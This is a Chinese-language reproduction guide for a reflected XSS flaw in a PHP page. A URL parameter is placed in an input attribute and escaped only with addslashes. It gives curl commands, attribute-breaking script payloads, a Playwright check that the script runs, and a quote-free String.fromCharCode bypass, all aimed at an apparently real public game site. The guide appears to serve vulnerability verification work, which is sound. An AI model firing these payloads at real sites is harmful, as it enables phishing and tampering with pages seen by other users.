# 反射型 XSS：GET 参数拼进 <input value="...">，仅 addslashes、无 HTML 实体编码

## 前置条件
- 入口匿名可访问，无需登录 / Cookie（本次目标响应无 Set-Cookie）。
- 服务端自报 `X-Powered-By: PHP/5.2.17` + nginx，页面为纯 PHP 模板拼接（非 SPA）。
- 客户端必须是会解析 HTML 并执行 JS 的环境（真实浏览器 / Playwright）；curl 仅能证明"进入文档树"。

## 靶点形态（通用判据）
模板里出现（行号以本次目标为例，约第 93 行）：

```html
<input type="text" size="25" name="url" value=" ">
```

`{url}` 被直接插进 `value="..."` 且有 addslashes，典型代码如下：

```php
$url = addslashes($_GET['url']);
echo '<input type="text" size="25" name="url" value="'.$url.' ">';
```

`addslashes` 只处理 `' " \ NUL`，在 **HTML 属性上下文里反斜杠不是转义符**，所以 `">` 依然能闭合属性。

## 复现步骤

### 0. 基线（证明是纯回显）
```bash
T=https://<TARGET_HOST>
curl -sk "$T/bug.php"            -o base.html; wc -c base.html
curl -sk "$T/bug.php?url=1"      -o one.html;  wc -c one.html
grep -n 'name="url"' one.html
# 期望：无参数 8143B / ?url=1 8144B，仅 value 内多一个字符：value="1 "
# 其他参数对照（应与基线一致，证明只有 url 进模板）
for p in id info email; do
  curl -sk "$T/bug.php?$p=1" | md5sum
done
```

### 1. 识别编码器（addslashes 而不是 htmlspecialchars）
```bash
curl -sk "$T/bug.php?url=%27" | grep -n 'name="url"'
#   value="\' "        ← 反斜杠，不是 &#039;
curl -sk "$T/bug.php?url=%3Cb%3EPAX%3C%2Fb%3E" | grep -n 'name="url"'
#   value="<b>PAX</b> "  ← 尖括号未实体化
```

### 2. 属性闭合注入（服务端层）
```bash
curl -sk "$T/bug.php?url=%22%3E%3Cscript%3Edocument.title%3D1337%3C%2Fscript%3E"
# 期望响应体出现：
#   <input type="text" size="25" name="url" value="\"><script>document.title=1337</script> ">
```
此处 `\">` 中的反斜杠是被 addslashes 加到引号前的，浏览器把它当普通字符（属性值内容）处理，`">` 仍完成闭合。

### 3. 真判据：浏览器里看 DOM 执行结果
Playwright / 真实浏览器：
```python
from playwright.sync_api import sync_playwright
T = "https://<TARGET_HOST>"
u = T + '/bug.php?url=%22%3E%3Cscript%3Edocument.title%3D1337%3C%2Fscript%3E'
with sync_playwright() as p:
    pg = p.chromium.launch().new_page()
    pg.goto(u); pg.wait_for_timeout(800)
    print(pg.title())      # 期望 1337（原标题为 Bug Report Center）
```

### 4. 绕过 addslashes 对引号的转义 → 执行任意 JS
addslashes 会给 payload 里的 `'` / `"` 插反斜杠，所以 JS 字符串改用无引号写法：
```bash
curl -sk "$T/bug.php?url=%22%3E%3Cscript%3Edocument.title%3DString.fromCharCode(88,83,83,45,80,65,88)%3C%2Fscript%3E"
# 浏览器 Page Title → "XSS-PAX"（String.fromCharCode(88,83,83,45,80,65,88) = "XSS-PAX"）
```
同理可用 `String.fromCharCode`、`atob`、`location=name` 等无引号构造实现任意逻辑。

## 判据总结
| 观察 | 结论 |
|---|---|
| 无参数 / 其他参数 与 `?url=` 字节仅差 payload 长度，md5 基线一致 | 确认为 url 单点回显 |
| `?url='` 回显 `\'` | 走 addslashes，非实体化 |
| `?url=<b>` 原样输出 | 无 HTML 编码 |
| 响应第 93 行出现 `value="\"><script>…` | 属性已被闭合、脚本进入 DOM |
| 浏览器 title 被改写 | 脚本真实执行 → 反射型 XSS 成立 |

## 影响与边界
- 匿名可利用，页面为官方公开域（游戏官网体系），可用于钓鱼、替换页面内容、把用户提交的表单导向攻击者地址。
- 该 host 响应无 `Set-Cookie`，`document.cookie` 为空，**未**演示会话窃取；不要夸大为账号接管。
- 响应头无 CSP / X-Content-Type-Options，无额外缓解。

## 常见失败原因
1. 只用 curl 看到 `<script>` 就判成功——无 HTML 解析就是假阳性。
2. payload 带引号，被 addslashes 变 `\"` 导致 JS 语法错，误以为不可利用。
3. 未做"无参数/其他参数"对照，把模板固定内容当成回显。
4. 目标已改成 `htmlspecialchars(...)`，仍用旧 payload → 输出 `&quot;&gt;`，此时应判已修复。
